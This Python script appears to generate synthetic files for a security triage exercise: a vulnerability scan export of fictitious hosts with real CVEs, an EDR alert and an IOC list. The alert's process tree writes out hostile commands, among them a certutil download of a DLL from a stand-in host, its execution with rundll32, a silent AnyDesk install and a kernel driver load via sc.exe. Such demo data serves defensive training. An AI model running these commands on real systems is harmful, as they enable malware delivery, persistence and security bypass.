#!/usr/bin/env python3
"""Generate demo 07 files (stdlib only). All hosts/people fictitious."""
import csv, json, os, sys
out = sys.argv[1] if len(sys.argv) > 1 else "files"
os.makedirs(out, exist_ok=True)
H = {  # host: (ip, os, role)
 "fw-edge01": ("10.20.0.1", "PAN-OS 10.2", "internet edge firewall / GlobalProtect"),
 "rtr-core01": ("10.20.0.2", "Cisco IOS XE 17.6", "core router, web UI enabled"),
 "vpn-gw01": ("10.20.0.10", "Ivanti Connect Secure 22.6", "remote-access VPN, internet facing"),
 "nsg-adc01": ("10.20.0.20", "NetScaler ADC 13.1", "load balancer / gateway, internet facing"),
 "dc01": ("10.20.1.10", "Windows Server 2019", "domain controller"),
 "print-srv01": ("10.20.1.30", "Windows Server 2019", "PaperCut print server"),
 "mft-srv01": ("10.20.10.15", "Windows Server 2016", "MOVEit Transfer, DMZ"),
 "app-java01": ("10.20.10.30", "Ubuntu 20.04", "Java web app"),
 "web-ext01": ("10.20.10.40", "Windows Server 2019", "Apache + PHP-CGI, DMZ"),
 "build-lnx01": ("10.20.20.11", "Debian 11", "internal build server"),
 "db-pg01": ("10.20.20.25", "Debian 11", "PostgreSQL server"),
 "wks-fin-042": ("10.20.30.42", "Windows 10 22H2", "finance workstation"),
}
F = [  # host, cve, cvss, severity, title
 ("fw-edge01","CVE-2024-3400",10.0,"PAN-OS GlobalProtect command injection"),
 ("rtr-core01","CVE-2023-20198",10.0,"Cisco IOS XE Web UI privilege escalation"),
 ("rtr-core01","CVE-2023-20273",7.2,"Cisco IOS XE Web UI command injection"),
 ("vpn-gw01","CVE-2023-46805",8.2,"Ivanti Connect Secure authentication bypass"),
 ("vpn-gw01","CVE-2024-21887",9.1,"Ivanti Connect Secure command injection"),
 ("nsg-adc01","CVE-2023-4966",7.5,"NetScaler ADC/Gateway information disclosure (session token leak)"),
 ("nsg-adc01","CVE-2016-2183",7.5,"TLS 64-bit block cipher (SWEET32)"),
 ("dc01","CVE-2020-1472",10.0,"Netlogon elevation of privilege"),
 ("dc01","CVE-2021-34527",8.8,"Windows Print Spooler remote code execution"),
 ("dc01","CVE-2024-38077",9.8,"Windows Remote Desktop Licensing RCE"),
 ("print-srv01","CVE-2023-27350",9.8,"PaperCut MF/NG improper access control"),
 ("print-srv01","CVE-2024-0727",5.5,"OpenSSL PKCS12 NULL dereference"),
 ("print-srv01","CVE-2023-52425",7.5,"libexpat DoS with large tokens"),
 ("mft-srv01","CVE-2023-34362",9.8,"MOVEit Transfer SQL injection"),
 ("app-java01","CVE-2021-44228",10.0,"Apache Log4j2 JNDI remote code execution"),
 ("app-java01","CVE-2022-42889",9.8,"Apache Commons Text interpolation RCE"),
 ("app-java01","CVE-2024-24790",9.8,"Go net/netip IPv4-mapped address handling"),
 ("app-java01","CVE-2023-4911",7.8,"glibc ld.so GLIBC_TUNABLES buffer overflow"),
 ("app-java01","CVE-2022-32221",9.8,"curl POST following PUT confusion"),
 ("web-ext01","CVE-2024-4577",9.8,"PHP-CGI argument injection"),
 ("web-ext01","CVE-2023-25690",9.8,"Apache httpd mod_proxy request smuggling"),
 ("web-ext01","CVE-2022-41741",7.8,"nginx mp4 module memory corruption"),
 ("build-lnx01","CVE-2024-45491",9.8,"libexpat dtdCopy integer overflow"),
 ("build-lnx01","CVE-2024-45492",9.8,"libexpat nextScaffoldPart integer overflow"),
 ("build-lnx01","CVE-2023-45853",9.8,"zlib minizip zipOpenNewFileInZip4_64 overflow"),
 ("build-lnx01","CVE-2022-37434",9.8,"zlib inflateGetHeader heap overflow"),
 ("build-lnx01","CVE-2023-24538",9.8,"Go html/template backtick handling"),
 ("build-lnx01","CVE-2022-22822",9.8,"libexpat addBinding integer overflow"),
 ("build-lnx01","CVE-2023-38545",9.8,"curl SOCKS5 heap buffer overflow"),
 ("build-lnx01","CVE-2024-1086",7.8,"Linux kernel nf_tables use-after-free"),
 ("db-pg01","CVE-2024-6387",8.1,"OpenSSH sshd signal handler race (regreSSHion)"),
 ("db-pg01","CVE-2022-48174",9.8,"BusyBox ash stack overflow"),
 ("db-pg01","CVE-2023-31484",8.1,"Perl CPAN.pm TLS certificate not verified"),
 ("db-pg01","CVE-2023-48795",5.9,"SSH Terrapin prefix truncation"),
 ("db-pg01","CVE-2024-2511",5.9,"OpenSSL TLSv1.3 session memory growth"),
 ("db-pg01","CVE-2023-5678",5.3,"OpenSSL DH excessive time"),
 ("wks-fin-042","CVE-2023-21716",9.8,"Microsoft Word RTF remote code execution"),
 ("wks-fin-042","CVE-2017-11882",7.8,"Microsoft Office Equation Editor memory corruption"),
 ("wks-fin-042","CVE-2021-40444",7.8,"MSHTML remote code execution"),
 ("wks-fin-042","CVE-2022-30190",7.8,"MSDT 'Follina' remote code execution"),
]
def sev(s): return "Critical" if s >= 9 else "High" if s >= 7 else "Medium"
with open(f"{out}/vuln_scan_export.csv", "w", newline="") as f:
    w = csv.writer(f); w.writerow(["finding_id","hostname","ip","os","asset_role","cve","cvss_v3","severity","title","first_seen","scanner"])
    for i, (h, c, s, t) in enumerate(sorted(F, key=lambda x: -x[2]), 1):
        ip, o, r = H[h]
        w.writerow([f"F-{i:04d}", f"{h}.corp.example", ip, o, r, c, s, sev(s), t, "2026-11-28", "DemoScan 4.2"])
DLL_SHA256 = "5f2b7c1e9a3d48e0b6c4f1a2d7e9b3c58a1f0e6d4c2b9a7e3f5d1c8b6a4e2f01"  # synthetic
ANY_SHA256 = "9e1c4a7b2d5f8e3a6c0b9d2f5a8e1c4b7d0a3f6e9c2b5d8a1f4e7c0b3d6a9f12"  # synthetic
DRV_SHA256 = "01aa278b07b58dc46c84bd0b1b5c8e9ee4e62ea0bf7a695862444af32e87f1fd"  # public LOLDrivers RTCore64.sys hash
DRV_MD5 = "2d8e4f38b36c334d0a32a7324832501d"
host = "wks-fin-042.corp.example"
alert = {
 "alert_id": "EDR-2026-12-09-000731", "product": "DemoEDR 7", "severity": "high",
 "title": "Suspicious Office child process chain with remote tool install and driver load",
 "host": {"hostname": host, "ip": "10.20.30.42", "os": "Windows 10 22H2", "user": "CORP\\alex.demo"},
 "first_event": "2026-12-09T08:14:02Z", "last_event": "2026-12-09T08:31:47Z",
 "process_tree": [
  {"ts":"2026-12-09T08:14:02Z","pid":4120,"ppid":3388,"image":"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE","cmdline":"\"WINWORD.EXE\" /n \"C:\\Users\\alex.demo\\Downloads\\Invoice_Q4_2026.docm\"","parent_image":"C:\\Windows\\explorer.exe","note":"opened from email attachment (Outlook temp -> Downloads)"},
  {"ts":"2026-12-09T08:14:09Z","pid":5544,"ppid":4120,"image":"C:\\Windows\\System32\\cmd.exe","cmdline":"cmd.exe /c certutil.exe -urlcache -split -f http://cdn-update.files.test/a.txt C:\\ProgramData\\a.dll","parent_image":"WINWORD.EXE"},
  {"ts":"2026-12-09T08:14:10Z","pid":5612,"ppid":5544,"image":"C:\\Windows\\System32\\certutil.exe","cmdline":"certutil.exe -urlcache -split -f http://cdn-update.files.test/a.txt C:\\ProgramData\\a.dll","parent_image":"cmd.exe"},
  {"ts":"2026-12-09T08:14:14Z","pid":5790,"ppid":5544,"image":"C:\\Windows\\System32\\rundll32.exe","cmdline":"rundll32.exe C:\\ProgramData\\a.dll,Start","parent_image":"cmd.exe"},
  {"ts":"2026-12-09T08:22:31Z","pid":6012,"ppid":5790,"image":"C:\\ProgramData\\AnyDesk.exe","cmdline":"\"C:\\ProgramData\\AnyDesk.exe\" --install \"C:\\ProgramData\\AnyDesk\" --start-with-win --silent","parent_image":"rundll32.exe"},
  {"ts":"2026-12-09T08:31:40Z","pid":6230,"ppid":5790,"image":"C:\\Windows\\System32\\sc.exe","cmdline":"sc.exe create rtcore type= kernel binPath= C:\\ProgramData\\RTCore64.sys","parent_image":"rundll32.exe"},
 ],
 "file_events": [
  {"ts":"2026-12-09T08:14:11Z","action":"create","path":"C:\\ProgramData\\a.dll","sha256":DLL_SHA256,"size":148480,"signed":False},
  {"ts":"2026-12-09T08:22:29Z","action":"create","path":"C:\\ProgramData\\AnyDesk.exe","sha256":ANY_SHA256,"signer":"(as reported) philandro Software GmbH","note":"remote access tool, not in software inventory"},
  {"ts":"2026-12-09T08:31:38Z","action":"create","path":"C:\\ProgramData\\RTCore64.sys","sha256":DRV_SHA256,"md5":DRV_MD5},
 ],
 "driver_loads": [{"ts":"2026-12-09T08:31:47Z","name":"RTCore64.sys","path":"C:\\ProgramData\\RTCore64.sys","sha256":DRV_SHA256,"md5":DRV_MD5,"service":"rtcore"}],
 "network": [
  {"ts":"2026-12-09T08:14:10Z","pid":5612,"image":"certutil.exe","dst_domain":"cdn-update.files.test","dst_ip":"203.0.113.77","dst_port":80,"proto":"tcp","http":"GET /a.txt"},
  {"ts":"2026-12-09T08:15:02Z","pid":5790,"image":"rundll32.exe","dst_ip":"52.29.110.17","dst_port":443,"proto":"tcp","bytes_out":18342,"note":"periodic, ~60 s interval"},
  {"ts":"2026-12-09T08:23:05Z","pid":6012,"image":"AnyDesk.exe","dst_ip":"198.51.100.23","dst_port":6568,"proto":"tcp"},
 ],
}
json.dump(alert, open(f"{out}/edr_alert.json","w"), indent=2)
iocs = ["# IOCs from EDR-2026-12-09-000731 (mixed types, unsorted)",
 "cdn-update.files.test","203.0.113.77","52.29.110.17","198.51.100.23",
 "http://cdn-update.files.test/a.txt", DLL_SHA256, ANY_SHA256, DRV_SHA256, DRV_MD5,
 "certutil.exe","rundll32.exe","AnyDesk.exe","RTCore64.sys","C:\\ProgramData\\a.dll","Invoice_Q4_2026.docm"]
open(f"{out}/iocs.txt","w").write("\n".join(iocs)+"\n")
print("ok", len(F), "findings")
